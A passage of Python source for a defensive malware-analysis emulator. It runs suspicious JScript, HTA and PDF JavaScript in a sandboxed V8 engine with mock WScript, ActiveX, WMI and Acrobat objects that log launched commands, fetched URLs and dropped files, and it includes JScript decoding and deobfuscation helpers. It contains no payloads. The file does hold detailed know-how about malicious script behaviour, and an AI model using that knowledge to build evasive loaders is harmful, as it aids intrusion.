    Windows: function () { return collection([], "ShellWindows"); }, MinimizeAll: function () {}, Explore: function (p) { logObj("Shell.Application.Explore " + str(p)); },
    ServiceStart: function (n) { logObj("Shell.Application.ServiceStart " + str(n)); return true; }, IsServiceRunning: function () { return false; }
  }, "Shell.Application");
}
function mkDict() {
  var keys = [], vals = [];
  function idx(k) { for (var i = 0; i < keys.length; i++) if (keys[i] === k) return i; return -1; }
  var d = {
    Add: function (k, v) { if (idx(k) < 0) { keys.push(k); vals.push(v); } },
    Item: function (k, v) { var i = idx(k); if (arguments.length > 1) { if (i < 0) { keys.push(k); vals.push(v); } else vals[i] = v; return v; } return i < 0 ? undefined : vals[i]; },
    Exists: function (k) { return idx(k) >= 0; }, Keys: function () { return keys.slice(); }, Items: function () { return vals.slice(); },
    Remove: function (k) { var i = idx(k); if (i >= 0) { keys.splice(i, 1); vals.splice(i, 1); } }, RemoveAll: function () { keys = []; vals = []; },
    get Count() { return keys.length; }, CompareMode: 0
  };
  return CI(d, "Scripting.Dictionary");
}
function hexDecode(h) { h = str(h).replace(/[^0-9a-fA-F]/g, ""); var o = ""; for (var i = 0; i + 1 < h.length; i += 2) o += realFCC(parseInt(h.substr(i, 2), 16)); return o; }
function hexEncode(s) { s = str(s); var o = ""; for (var i = 0; i < s.length; i++) o += ("0" + (s.charCodeAt(i) & 255).toString(16)).slice(-2); return o; }
function mkNode(tag) {
  return CI({nodeName: str(tag), tagName: str(tag), dataType: "", text: "", __typed: null,
    get nodeTypedValue() { var dt = str(this.dataType).toLowerCase(); if (dt === "bin.base64") return G.atob(this.text); if (dt === "bin.hex") return hexDecode(this.text); return this.text; },
    set nodeTypedValue(v) { var dt = str(this.dataType).toLowerCase(); var b = binStr(v); this.text = dt === "bin.base64" ? G.btoa(b) : (dt === "bin.hex" ? hexEncode(b) : b); },
    appendChild: function (c) { return c; }, setAttribute: function () {}, getAttribute: function () { return ""; }, childNodes: collection([], "NodeList")
  }, "IXMLDOMElement");
}
function mkDom() {
  return CI({async: false, documentElement: null, xml: "", parseError: CI({errorCode: 0, reason: ""}, "parseError"),
    createElement: function (t) { return mkNode(t); }, loadXML: function (s) { this.xml = str(s); logObj("DOMDocument.loadXML " + clip(s, 200)); return true; },
    load: function (u) { addUrl(u); logObj("DOMDocument.load " + str(u)); return true; }, selectSingleNode: function () { return mkNode("node"); },
    selectNodes: function () { return collection([], "NodeList"); }, getElementsByTagName: function () { return collection([], "NodeList"); },
    createTextNode: function (t) { return mkNode("#text"); }, transformNode: function () { return ""; }, setProperty: function () {}, appendChild: function (c) { return c; }
  }, "MSXML2.DOMDocument");
}
function mkWmiProcess() {
  return CI({Create: function (cmd) { logObj("Win32_Process.Create"); push(cap.runs, str(cmd)); return 0; }}, "Win32_Process");
}
function mkWmi(moniker) {
  if (/win32_process\s*$/i.test(str(moniker))) return mkWmiProcess();
  return CI({
    Get: function (cls) { if (/win32_process(startup)?$/i.test(str(cls))) return mkWmiProcess(); return generic("WMI " + str(cls)); },
    ExecQuery: function (q) { logObj("WMI.ExecQuery " + str(q)); return collection([], "SWbemObjectSet"); },
    InstancesOf: function (c) { logObj("WMI.InstancesOf " + str(c)); return collection([], "SWbemObjectSet"); },
    ExecMethod: function (c, m) { logObj("WMI.ExecMethod " + str(c) + "." + str(m)); return generic("WMI result"); }
  }, "SWbemServices");
}
function createObject(progid) {
  var p = str(progid).toLowerCase().trim();
  logObj("CreateObject " + str(progid));
  if (p === "wscript.shell") return mkShell();
  if (p === "scripting.filesystemobject") return mkFSO();
  if (p === "adodb.stream") return mkStream();
  if (/xmlhttp|winhttp/.test(p)) return mkHttp(progid);
  if (p === "shell.application") return mkShellApp();
  if (p === "scripting.dictionary") return mkDict();
  if (/domdocument|xmldom/.test(p)) return mkDom();
  if (p === "wscript.network") return CI({UserName: CFG.env.USERNAME, ComputerName: CFG.env.COMPUTERNAME, UserDomain: CFG.env.USERDOMAIN,
    MapNetworkDrive: function (d, u) { logObj("MapNetworkDrive " + str(d) + " " + str(u)); }, EnumNetworkDrives: function () { return collection([], "Drives"); }}, "WScript.Network");
  if (p === "wbemscripting.swbemlocator") return CI({ConnectServer: function () { return mkWmi(""); }}, "SWbemLocator");
  return generic(str(progid));
}
function getObject(name, cls) {
  var n = str(name); logObj("GetObject " + n + (cls ? " " + str(cls) : ""));
  if (/^winmgmts/i.test(n)) return mkWmi(n);
  if (/^script:|^scriptlet:/i.test(n)) addUrl(n.replace(/^script(let)?:/i, ""));
  return generic("GetObject(" + n + ")");
}
G.ActiveXObject = function ActiveXObject(p) { return createObject(p); };
G.GetObject = getObject;
G.CreateObject = createObject;

/* ---- WScript host ---- */
if (CFG.mode === "wsh" || CFG.mode === "browser") {
  var wargs = callable(function (i) { return undefined; }, {Item: function () { return undefined; }, Count: function () { return 0; }, Unnamed: collection([], "Unnamed"),
    Named: CI({Exists: function () { return false; }, Item: function () { return undefined; }, Count: function () { return 0; }}, "Named"), ShowUsage: function () {}}, "Arguments");
  try { Object.defineProperty(wargs, "length", {value: 0}); } catch (e) {}
  var stdout = CI({Write: function (s) { push(cap.output, str(s)); }, WriteLine: function (s) { push(cap.output, str(s)); }, WriteBlankLines: function () {}, Close: function () {}}, "StdOut");
  G.WScript = CI({
    Echo: function () { push(cap.output, Array.prototype.slice.call(arguments).map(str).join(" ")); },
    Sleep: function () {}, Quit: function () { throw new Error("__NPA_QUIT__"); },
    Arguments: wargs, ScriptFullName: CFG.scriptdir + "\\" + CFG.scriptname, ScriptName: CFG.scriptname, Path: "C:\\Windows\\System32",
    FullName: "C:\\Windows\\System32\\wscript.exe", Name: "Windows Script Host", Version: "5.812", BuildVersion: 10240, Interactive: true, Timeout: 0,
    CreateObject: function (p) { return createObject(p); }, GetObject: function (p, c) { return getObject(p, c); },
    ConnectObject: function () {}, DisconnectObject: function () {}, StdOut: stdout, StdErr: stdout, StdIn: reader("")
  }, "WScript");
  G.WSH = G.WScript;
}

/* ---- browser (HTA / HTML) ---- */
if (CFG.mode === "browser") {
  var loc = {get href() { return "about:blank"; }, set href(v) { addUrl(v); logObj("location.href = " + str(v)); },
    assign: function (u) { addUrl(u); }, replace: function (u) { addUrl(u); }, reload: function () {}, toString: function () { return "about:blank"; },
    protocol: "file:", host: "", hostname: "", pathname: "/", search: "", hash: ""};
  var element = function (tag, id) {
    var el = {tagName: str(tag).toUpperCase(), id: str(id || ""), style: {}, innerHTML: "", innerText: "", outerHTML: "", textContent: "", value: "", text: "", src: "", href: "", className: "",
      childNodes: [], children: [], attributes: [], parentNode: null,
      appendChild: function (c) { logObj("appendChild " + str(c && c.tagName)); return c; }, removeChild: function (c) { return c; }, insertBefore: function (c) { return c; },
      setAttribute: function (n, v) { this[str(n)] = v; }, getAttribute: function (n) { var v = this[str(n)]; return v === undefined ? null : v; },
      addEventListener: function () {}, attachEvent: function () {}, click: function () { logObj("click " + str(this.href || this.id)); if (this.href) addUrl(this.href); },
      focus: function () {}, blur: function () {}, submit: function () { logObj("form.submit " + str(this.action)); if (this.action) addUrl(this.action); },
      getElementsByTagName: function () { return []; }, querySelector: function () { return element("div"); }, querySelectorAll: function () { return []; },
      insertAdjacentHTML: function (p, h) { push(cap.writes, str(h)); },
      __onset: function (k, v) {
        if (k === "src" || k === "href" || k === "action" || k === "data" || k === "codebase") addUrl(v);
        else if (k === "innerhtml" || k === "outerhtml") push(cap.writes, str(v));
        else if ((k === "text" || k === "textcontent" || k === "innertext") && this.tagName === "SCRIPT") push(cap.evals, str(v));
      }};
    return CI(el, "element " + str(tag));
  };
  var doc = CI({
    write: function () { push(cap.writes, Array.prototype.slice.call(arguments).map(str).join("")); },
    writeln: function () { push(cap.writes, Array.prototype.slice.call(arguments).map(str).join("") + "\n"); },
    getElementById: function (id) { return element("div", id); }, getElementsByTagName: function () { return []; }, getElementsByName: function () { return []; },
    getElementsByClassName: function () { return []; }, querySelector: function () { return element("div"); }, querySelectorAll: function () { return []; },
    createElement: function (t) { return element(t); }, createTextNode: function (t) { return element("#text"); },
    body: element("body"), head: element("head"), documentElement: element("html"), all: generic("document.all"), forms: [], scripts: [], images: [], links: [],
    cookie: "", title: "", URL: "about:blank", referrer: "", domain: "", readyState: "complete", location: loc, parentWindow: G,
    open: function () { return this; }, close: function () {}, addEventListener: function () {}, attachEvent: function () {}, execCommand: function () { return true; },
    __onset: function (k, v) { if (k === "location" || k === "url") addUrl(v); }
  }, "document");
  G.document = doc; G.window = G; G.self = G; G.top = G; G.parent = G; G.frames = []; G.opener = null;
  Object.defineProperty(G, "location", {get: function () { return loc; }, set: function (v) { addUrl(v); logObj("location = " + str(v)); }, configurable: true});
  G.navigator = {userAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64; Trident/7.0; rv:11.0) like Gecko", appName: "Microsoft Internet Explorer",
    appVersion: "5.0 (Windows NT 10.0; Win64; x64; Trident/7.0)", platform: "Win32", language: "en-US", userLanguage: "en-US", cookieEnabled: true, javaEnabled: function () { return false; }};
  G.screen = {width: 1920, height: 1080, availWidth: 1920, availHeight: 1040, colorDepth: 24};
  G.alert = function (m) { push(cap.output, "alert: " + str(m)); }; G.confirm = function () { return true; }; G.prompt = function () { return ""; };
  G.close = function () { logObj("window.close"); }; G.moveTo = function () {}; G.resizeTo = function () {}; G.focus = function () {}; G.blur = function () {};
  G.open = function (u) { addUrl(u); logObj("window.open " + str(u)); return G; }; G.navigate = function (u) { addUrl(u); };
  G.execScript = function (code, lang) { push(cap.evals, str(code)); if (!lang || /^j/i.test(str(lang))) { try { return realEval(str(code)); } catch (e) {} } };
  G.attachEvent = function () {}; G.addEventListener = function () {}; G.detachEvent = function () {};
  G.XMLHttpRequest = function XMLHttpRequest() { return mkHttp("XMLHttpRequest"); };
  G.fetch = function (u) { addUrl(typeof u === "string" ? u : (u && u.url)); return Promise.resolve({ok: true, status: 200, text: function () { return Promise.resolve(CFG.fake); }, json: function () { return Promise.resolve({}); }}); };
  G.Image = function () { return element("img"); };
  G.external = generic("window.external"); G.clipboardData = CI({setData: function (t, v) { logObj("clipboardData.setData " + clip(v, 300)); return true; }, getData: function () { return ""; }}, "clipboardData");
}

/* ---- Acrobat ---- */
if (CFG.mode === "acrobat") {
  var field = function (name) {
    return CI({name: str(name), value: "", valueAsString: "", display: 0, hidden: false, readonly: false, type: "text", rect: [0, 0, 0, 0],
      setAction: function (trig, code) { push(cap.evals, str(code)); logObj("Field.setAction " + str(trig)); }, setFocus: function () {},
      buttonImportIcon: function () { return 0; }, buttonSetCaption: function () {}, getArray: function () { return []; }}, "Field " + str(name));
  };
  G.app = CI({
    alert: function (m) { var msg = (m && typeof m === "object" && m.cMsg !== undefined) ? str(m.cMsg) : str(m); push(cap.output, "app.alert: " + msg); return 1; },
    launchURL: function (u) { addUrl(u); logObj("app.launchURL " + str(u)); }, viewerVersion: 11.0, viewerType: "Reader", viewerVariation: "Reader",
    platform: "WIN", language: "ENU", formsVersion: 11.0, numPlugIns: 0, plugIns: [], printerNames: [], activeDocs: [], fullscreen: false,
    setTimeOut: function (code, ms) { if (typeof code === "string") push(cap.evals, code); return addTimer(code, []); },
    setInterval: function (code, ms) { if (typeof code === "string") push(cap.evals, code); return addTimer(code, []); },
    clearTimeOut: function (t) { clearTimer(t); }, clearInterval: function (t) { clearTimer(t); },
    response: function () { return ""; }, beep: function () {}, openDoc: function (p) { logObj("app.openDoc " + str(p && p.cPath || p)); return generic("Doc"); },
    mailMsg: function (o) { logObj("app.mailMsg " + str(o && o.cTo || o)); }, execMenuItem: function (m) { logObj("app.execMenuItem " + str(m)); },
    getPath: function () { return "/C/Users/user/Documents"; }, newDoc: function () { return generic("Doc"); }, trustedFunction: function (f) { return f; },
    beginPriv: function () {}, endPriv: function () {}, doc: generic("app.doc"), media: generic("app.media"), fs: generic("app.fs"), thermometer: generic("app.thermometer")
  }, "app");
  G.util = {printf: function (fmt) { var a = Array.prototype.slice.call(arguments, 1), i = 0; return str(fmt).replace(/%[-+ 0#,]*\d*(?:\.\d+)?[sdxXf]/g, function () { return str(a[i++]); }); },
    printd: function (f, d) { return str(d); }, printx: function (f, s) { return str(s); }, scand: function () { return null; },
    byteToChar: function (n) { return realFCC(n); }, stringToStream: function (s) { return {read: function () { return str(s); }, __s: str(s)}; },
    streamToString: function (s) { return s && s.__s !== undefined ? s.__s : (s && s.read ? str(s.read()) : str(s)); },
    crackURL: function (u) { addUrl(u); return {cScheme: "", cHost: "", cPath: ""}; }, iconStreamFromIcon: function () { return null; }, readFileIntoStream: function () { return null; }};
  G.Collab = {getIcon: function (n) { logObj("Collab.getIcon " + clip(n, 200)); return null; }, collectEmailInfo: function (o) { logObj("Collab.collectEmailInfo " + clip(o && o.msg, 200)); return {}; }};
  G.event = {target: G, name: "Open", type: "Doc", value: "", change: "", rc: true, willCommit: true, targetName: ""};
  G.display = {visible: 0, hidden: 1, noPrint: 2, noView: 3};
  G.color = {black: ["G", 0], white: ["G", 1], red: ["RGB", 1, 0, 0]};
  G.SOAP = generic("SOAP"); G.Net = generic("Net"); G.xfa = generic("xfa"); G.identity = {name: "user", loginName: "user", email: ""};
  G.info = {Title: "", Author: "", Subject: "", Keywords: "", Creator: "", Producer: ""};
  G.numPages = 1; G.pageNum = 0; G.documentFileName = "sample.pdf"; G.path = "/C/Users/user/Documents/sample.pdf";
  G.URL = "file:///C:/Users/user/Documents/sample.pdf"; G.filesize = 1024; G.dataObjects = [];
  G.exportDataObject = function (o) { var n = str(o && o.cName); logObj("exportDataObject " + n + " nLaunch=" + str(o && o.nLaunch)); if (o && o.nLaunch) push(cap.runs, "exportDataObject launch: " + n); };
  G.importDataObject = function (n) { logObj("importDataObject " + str(n)); return true; };
  G.createDataObject = function (o) { var n = str(o && o.cName); logObj("createDataObject " + n); fsWrite(n, str(o && o.cValue), false); };
  G.getDataObjectContents = function () { return G.util.stringToStream(""); };
  G.submitForm = function (o) { var u = (typeof o === "string") ? o : (o && o.cURL); addUrl(u); logObj("submitForm " + str(u)); };
  G.mailDoc = function (o) { logObj("mailDoc " + str(o && o.cTo)); }; G.mailForm = G.mailDoc;
  G.getURL = function (u) { addUrl(u); }; G.launchURL = function (u) { addUrl(u); };
  G.getField = function (n) { return field(n); }; G.getNthFieldName = function () { return ""; }; G.numFields = 0;
  G.getAnnots = function () { return []; }; G.getAnnot = function () { return null; }; G.getAnnots3D = function () { return []; }; G.syncAnnotScan = function () {};
  G.getPageNthWord = function () { return ""; }; G.getPageNumWords = function () { return 0; }; G.getPageNthWordQuads = function () { return []; };
  G.addScript = function (n, code) { push(cap.evals, str(code)); logObj("addScript " + str(n)); };
  G.setPageAction = function (p, t, code) { push(cap.evals, str(code)); }; G.setAction = function (t, code) { push(cap.evals, str(code)); };
  G.print = function () { logObj("print"); }; G.closeDoc = function () {}; G.saveAs = function (p) { logObj("saveAs " + str(p)); }; G.gotoNamedDest = function () {};
  G.addField = function (n) { return field(n); }; G.removeField = function () {}; G.resetForm = function () {}; G.calculateNow = function () {};
  G.getOCGs = function () { return []; }; G.bookmarkRoot = generic("bookmarkRoot"); G.media = generic("media");
}

Object.defineProperty(G, "__npa_drain", {enumerable: false, value: function () {
  var n = 0;
  while (timers.length && n < 300) {
    var t = timers.shift(); n++;
    try { if (typeof t.fn === "string") realEval(t.fn); else if (typeof t.fn === "function") t.fn.apply(G, t.args); }
    catch (e) { if (str(e && e.message).indexOf("__NPA_QUIT__") >= 0) break; push(cap.errors, str(e)); }
  }
  return n;
}});
Object.defineProperty(G, "__npa_dump", {enumerable: false, value: function () {
  var files = [];
  for (var p in cap.files) files.push({path: p, data: cap.files[p]});
  return JSON.stringify({evals: cap.evals, runs: cap.runs, urls: cap.urls, files: files, objects: cap.objects,
    output: cap.output, writes: cap.writes, strings: cap.strings, errors: cap.errors, eval_syntax_errors: evalBad,
    http: httpCount});
}});
/* primitive globals the sample defined (context for emulating its eval'd children) */
var preludeNames = new Set(Object.getOwnPropertyNames(G));
Object.defineProperty(G, "__npa_globals", {enumerable: false, value: function () {
  var out = {}, total = 0, names = Object.getOwnPropertyNames(G);
  for (var i = 0; i < names.length && i < 5000; i++) {
    var k = names[i]; if (preludeNames.has(k) || !/^[A-Za-z_$][\w$]*$/.test(k)) continue;
    var v; try { v = G[k]; } catch (e) { continue; }
    var t = typeof v;
    if (t === "string") { if (v.length > 131072 || total + v.length > 524288) continue; total += v.length; }
    else if (t !== "number" && t !== "boolean") continue;
    out[k] = v;
  }
  return JSON.stringify(out);
}});
})(globalThis);
"""


def _jsemu_cc_preprocess(code: str) -> str:
    """Resolve JScript conditional compilation (``/*@cc_on ... @*/``) for V8.

    The JScript engine treats these comments as code; V8 would ignore them.
    ``@if``/``@elif``/``@else``/``@end`` become ordinary ``if`` blocks and the
    ``@_jscript*`` / ``@_win32`` variables become constants.
    """
    if "@cc_on" not in code and "/*@" not in code:
        return code
    s = re.sub(r"/\*@cc_on", " ", code)
    s = re.sub(r"/\*@", " ", s)
    s = re.sub(r"@\*/", " ", s)
    s = re.sub(r"@cc_on\b", " ", s)
    s = re.sub(r"@set\s+@\w+\s*=\s*[^\r\n;]*", " ", s)
    consts = {"@_jscript_version": "5.8", "@_jscript_build": "16384", "@_jscript": "true",
              "@_win32": "true", "@_win64": "true", "@_x86": "false", "@_amd64": "true"}
    for k, v in consts.items():
        s = re.sub(re.escape(k) + r"\b", v, s)
    s = re.sub(r"@(?=[A-Za-z_])(?!if\b|elif\b|else\b|end\b)", "", s)

    out: list[str] = []
    i = 0
    n = len(s)
    while i < n:
        m = re.compile(r"@(if|elif|else|end)\b").search(s, i)
        if not m:
            out.append(s[i:])
            break
        out.append(s[i:m.start()])
        kw = m.group(1)
        j = m.end()
        if kw in ("if", "elif"):
            while j < n and s[j] in " \t\r\n":
                j += 1
            cond = "true"
            if j < n and s[j] == "(":
                depth, k = 0, j
                while k < n:
                    if s[k] == "(":
                        depth += 1
                    elif s[k] == ")":
                        depth -= 1
                        if depth == 0:
                            break
                    k += 1
                cond = s[j:k + 1]
                j = k + 1
            out.append(("if " if kw == "if" else "} else if ") + cond + " {")
        elif kw == "else":
            out.append("} else {")
        else:
            out.append("}")
        i = j
    return "".join(out)


def _jsemu_is_garbage(text: str) -> bool:
    """True for an eval'd string that is binary noise rather than code (mostly non-ASCII/control)."""
    if not text:
        return True
    sample = text[:65536]
    ok = sum(1 for c in sample if " " <= c <= "~" or c in "\t\r\n")
    return ok / len(sample) < 0.6


def _jsemu_context_js(globals_: dict) -> str:
    """Re-create primitive globals as JS ``var`` statements (bounded)."""
    parts: list[str] = []
    total = 0
    for k, v in (globals_ or {}).items():
        if not isinstance(k, str) or not _JSR_IDENT_RE.match(k) or k in ("eval", "Function", "WScript", "WSH"):
            continue
        if isinstance(v, bool) or isinstance(v, (int, float)) or isinstance(v, str):
            stmt = f"var {k} = {json.dumps(v)};"
            if total + len(stmt) > 600_000:
                break
            total += len(stmt)
            parts.append(stmt)
    return "\n".join(parts)


def _jsemu_guess_mode(code: str) -> str:
    if re.search(r"\bapp\s*\.\s*(alert|launchURL|setTimeOut|viewerVersion)|\bthis\s*\.\s*(exportDataObject|submitForm|getField|getAnnots)"
                 r"|\butil\s*\.\s*print[fd]|\bCollab\s*\.", code) and "WScript" not in code:
        return "acrobat"
    if re.search(r"\bdocument\s*\.\s*(write|getElementById|createElement)|\bwindow\s*\.", code) and "WScript" not in code:
        return "browser"
    return "wsh"


@provide("js_emulate")
def js_emulate(code: str, mode: str = "wsh", timeout_s: float | None = None,
               memory_mb: int | None = None, script_name: str = "sample.js",
               jscript_errors: bool | None = None, context: str = "") -> dict:
    """Emulate JScript/JavaScript in a fresh V8 isolate with zero host bindings.

    ``mode`` is ``"wsh"`` (WScript + ActiveX), ``"browser"`` (HTA/HTML: window,
    document, location + ActiveX) or ``"acrobat"`` (PDF JS: app/this/util/event).
    Returns ``{evals, runs, urls, files: [{path, data_b64}], objects, output,
    error}`` plus ``writes`` (document.write HTML) and ``strings`` (long
    String.fromCharCode/atob results).  Time and memory limits come from LIMITS.
    ``jscript_errors`` (default: ``mode == "wsh"``) gives ``Error`` the JScript
    ``new Error(number, description)`` semantics (``.number``/``.description``).
    ``context`` is JS run first (separately; errors ignored): the primitive
    globals of the parent script when emulating an eval'd child on its own.
    Extra keys: ``globals`` (primitive globals the code defined), ``http``
    (number of HTTP sends) and ``dropped_evals`` (eval'd strings that were not
    parseable binary garbage, e.g. a decryption of the fake HTTP response).
    """
    res = emu_empty_result()
    res.update({"writes": [], "strings": [], "mode": mode, "globals": {}, "http": 0, "dropped_evals": 0})
    mr_mod = optional_import("py_mini_racer")
    if mr_mod is None:
        res["error"] = "JS emulator unavailable (mini-racer not installed)"
        return res
    if mode not in ("wsh", "browser", "acrobat"):
        mode = "wsh"
    timeout = float(timeout_s or LIMITS["emulator_timeout_s"])
    mem = int(memory_mb or LIMITS["emulator_memory_mb"]) * 1024 * 1024
    cfg = {"mode": mode, "env": EMU_FAKE_ENV, "special": EMU_SPECIAL_FOLDERS, "fake": EMU_FAKE_RESPONSE,
           "scriptdir": EMU_SCRIPT_DIR, "scriptname": safe_filename(script_name, "sample.js"),
           "jscript_errors": bool(mode == "wsh" if jscript_errors is None else jscript_errors)}
    prelude = _JSEMU_PRELUDE.replace("__NPA_CFG__", json.dumps(cfg))
    code = _jsemu_cc_preprocess((code or "").lstrip("\ufeff"))
    t0 = time.monotonic()
    mr = mr_mod.MiniRacer()
    try:
        mr.set_hard_memory_limit(mem)
        mr.eval(prelude, timeout_sec=10)
        if context:
            with contextlib.suppress(Exception):
                mr.eval(context + "\n;void 0;", timeout_sec=5, max_memory=mem)
        fatal = False
        try:
            mr.eval(code + "\n;void 0;", timeout_sec=timeout, max_memory=mem)
        except mr_mod.JSTimeoutException:
            res["error"] = f"timeout after {timeout:g}s"
            fatal = True
        except mr_mod.JSOOMException:
            res["error"] = f"memory limit reached ({mem // (1024 * 1024)} MB)"
            fatal = True
        except mr_mod.JSParseException as exc:
            res["error"] = "syntax error: " + str(exc).splitlines()[0][:300]
        except mr_mod.JSEvalException as exc:
            msg = str(exc)
            if "__NPA_QUIT__" not in msg:
                res["error"] = "exception: " + " ".join(msg.split())[:300]
        if not fatal:
            remaining = max(0.5, timeout - (time.monotonic() - t0))
            try:
                mr.eval("__npa_drain()", timeout_sec=remaining, max_memory=mem)
            except mr_mod.JSTimeoutException:
                res["error"] = res["error"] or f"timeout after {timeout:g}s (timers)"
            except mr_mod.JSEvalException as exc:
                res["error"] = res["error"] or ("exception in timer: " + str(exc).splitlines()[0][:200])
        raw = None
        for limit in (mem, mem * 2):
            try:
                mr.set_hard_memory_limit(limit)
                raw = mr.eval("__npa_dump()", timeout_sec=10)
                break
            except mr_mod.JSEvalException:
                continue
        if not isinstance(raw, str):
            res["error"] = res["error"] or "could not read emulator state"
            return res
        cap = json.loads(raw)
        with contextlib.suppress(Exception):
            g = json.loads(mr.eval("__npa_globals()", timeout_sec=5))
            if isinstance(g, dict):
                res["globals"] = g
    except Exception as exc:  # noqa: BLE001 - emulator must never raise
        res["error"] = f"emulator failure: {type(exc).__name__}: {exc}"[:300]
        return res
    finally:
        with contextlib.suppress(Exception):
            mr.close()
    bad = {i for i in cap.get("eval_syntax_errors", []) if isinstance(i, int)}
    evals = []
    for i, e in enumerate(cap.get("evals", [])):
        if not e or e == EMU_FAKE_RESPONSE:
            continue
        if i in bad and _jsemu_is_garbage(e):
            res["dropped_evals"] += 1
            continue
        evals.append(e)
    res["evals"] = _emu_dedupe(evals)
    res["http"] = int(cap.get("http", 0) or 0)
    res["runs"] = _emu_dedupe(cap.get("runs", []))
    res["objects"] = _emu_dedupe(cap.get("objects", []))
    res["output"] = list(cap.get("output", []))[:_EMU_MAX_CAPTURE]
    res["writes"] = _emu_dedupe(cap.get("writes", []))
    res["strings"] = _emu_dedupe(cap.get("strings", []))
    urls = [u for u in cap.get("urls", []) if isinstance(u, str)]
    urls += emu_urls_in(res["strings"] + res["runs"])
    res["urls"] = _emu_dedupe(urls)
    files = []
    for f in cap.get("files", []):
        data = _emu_file_bytes(str(f.get("data", "")))
        files.append({"path": str(f.get("path", "")), "data_b64": base64.b64encode(data).decode()})
    res["files"] = files
    if cap.get("errors") and not res["error"]:
        res["error"] = "timer error: " + str(cap["errors"][0])[:200]
    res["duration_ms"] = int((time.monotonic() - t0) * 1000)
    return res


# --- JSE decoding (Windows Script Encoder) ----------------------------------
# The decoder lives in 51_emu_vbs (shared with VBE); jse_decode is the same
# algorithm.  Engines below look it up via service() so parts stay decoupled.

def _jsemu_layer_mode(layer: Any, text: str) -> str:
    mode = (layer.meta or {}).get("js_mode")
    if mode in ("wsh", "browser", "acrobat"):
        return mode
    if (layer.meta or {}).get("host") == "hta":
        return "browser"
    if (layer.source or "").lower().startswith("pdf") or "pdf" in (layer.source or "").lower():
        return "acrobat"
    return _jsemu_guess_mode(text)


@engine("jse-decode", tier="python", langs=("jse",), priority=20)
def _jsemu_jse_decode_engine(ctx: Any, layer: Any) -> list[Child] | None:
    """Decode a JScript.Encode (``#@~^...^#~@``) script into plain JScript."""
    dec = service("jse_decode")
    text = layer.text
    if dec is None or "#@~^" not in text:
        return None
    out = dec(text)
    if not out or out == text:
        return None
    return [Child(out.encode("utf-8"), technique="JScript.Encode (Windows Script Encoder) decode",
                  engine="jse-decode", kind="script", lang="jscript", name="decoded.js",
                  source=layer.label(), meta={k: v for k, v in (layer.meta or {}).items()
                                              if k in ("js_mode", "host")})]


@engine("js-emulator", tier="emulation", langs=("jscript", "jse"), priority=50)
def _jsemu_engine(ctx: Any, layer: Any) -> list[Child] | None:
    """Emulate JScript (JSE decoded first) and turn the captures into layers."""
    text = layer.text
    if "#@~^" in text:
        dec = service("jse_decode")
        if dec:
            text = dec(text)
    mode = _jsemu_layer_mode(layer, text)
    t0 = time.time()
    # HTA scripts run in mshta's JScript engine: JScript Error semantics too.
    jscript = mode == "wsh" or (layer.meta or {}).get("host") == "hta"
    ctxmap = getattr(ctx, "_jsemu_context", None)
    if not isinstance(ctxmap, dict):
        ctxmap = {}
        with contextlib.suppress(Exception):
            ctx._jsemu_context = ctxmap
    context = _jsemu_find_context(ctx, layer, ctxmap)
    res = js_emulate(text, mode=mode, script_name=layer.name or "sample.js", jscript_errors=jscript,
                     context=context)
    ms = int((time.time() - t0) * 1000)
    layer.meta["emulation"] = emu_summary_meta(res)
    ctx.audit_event("js-emulator", "emulate", detail=f"mode={mode} evals={len(res['evals'])} "
                    f"runs={len(res['runs'])} urls={len(res['urls'])} files={len(res['files'])} "
                    f"error={res['error'] or '-'}", duration_ms=ms)
    for s in res.get("output", [])[:20]:
        if s:
            layer.notes.append(f"Emulator output: {s[:300]}")
    if res.get("dropped_evals"):
        layer.notes.append(f"Emulator: {res['dropped_evals']} eval'd string(s) were unparseable binary "
                           "(decryption of the emulator's fake download response) and were ignored")
    kids = emu_children(ctx, layer, res, "js-emulator", eval_lang=None)
    if kids and res.get("globals"):
        # eval'd code runs in the parent's global scope: remember the parent's primitive
        # globals so the child layer (and its descendants) can be emulated on its own.
        cjs = _jsemu_context_js(res["globals"])
        if cjs:
            for k in kids:
                if (k.meta or {}).get("capture") == "eval" and len(ctxmap) < 200:
                    ctxmap.setdefault(sha256_hex(k.data), cjs)
    if (not kids and res.get("http") and res.get("urls") and not res.get("evals")
            and not res.get("runs") and not res.get("files")):
        # The script's next stage is only obtainable from the network: nothing is left to
        # decode offline.  Returning the layer itself makes the pipeline settle it ("final").
        layer.meta["remote_stage"] = True
        layer.notes.append(f"Next stage is downloaded at runtime ({len(res['urls'])} URL(s) fetched in "
                           "emulation); nothing further to decode offline")
        return [Child(layer.data, technique="Emulated to network fetch (remote next stage)",
                      engine="js-emulator", kind="script", lang=layer.lang, name=layer.name,
                      source=layer.label(), meta={"capture": "settled"})]
    return kids


def _jsemu_find_context(ctx: Any, layer: Any, ctxmap: dict) -> str:
    """Global-variable context recorded for this layer or its nearest ancestor."""
    if not ctxmap:
        return ""
    by_id = {lyr.id: lyr for lyr in getattr(ctx, "layers", []) or []}
    cur, hops = layer, 0
    while cur is not None and hops < 64:
        js = ctxmap.get(cur.sha256)
        if js:
            return js
        cur = by_id.get(cur.parent) if cur.parent is not None else None
        hops += 1
    return ""


# --- obfuscator.io string-array resolver (research items 15 + 16) -----------
# Sources:
#  * CASCADE (Jiang et al., ICSE-SEIP 2026, arXiv 2507.17691): locate the
#    obfuscator.io prelude (string array, rotate IIFE, fetcher), verify their
#    dependency graph, execute ONLY those statements in a sandboxed JS engine
#    and inline each constant-argument fetcher call with its result; then
#    constant-fold.  Its global lookup table resolves aliases of the fetcher.
#  * webcrack (MIT) and restringer (MIT): the structural shapes of the string
#    array, rotator and decoder and the "remove the prelude once every call is
#    inlined" rule.  Ideas only; no code was copied.
#  * JSIMPLIFIER (Zhou et al., NDSS 2026, arXiv 2512.14070): single-assignment
#    alias, wrapper-function and proxy-object inlining.
# The isolate used here is a fresh MiniRacer with no host bindings and no mocks
# at all; it only ever sees the prelude, alias and wrapper statements and
# constant-argument call expressions.

_JSR_MAX_CODE = 2 * 1024 * 1024
_JSR_MIN_STRINGS = 20
_JSR_ROUNDS = 6
_JSR_TOKEN_RE = re.compile(
    r"(?P<ws>\s+)"
    r"|(?P<com>//[^\n]*|/\*.*?\*/)"
    r"|(?P<str>'(?:[^'\\\n]|\\.)*'|\"(?:[^\"\\\n]|\\.)*\")"
    r"|(?P<tpl>`(?:[^`\\]|\\.)*`)"
    r"|(?P<num>0[xX][0-9a-fA-F_]+n?|0[oO][0-7_]+n?|0[bB][01_]+n?"
    r"|(?:\d[\d_]*\.?[\d_]*|\.\d[\d_]*)(?:[eE][+-]?\d+)?n?)"
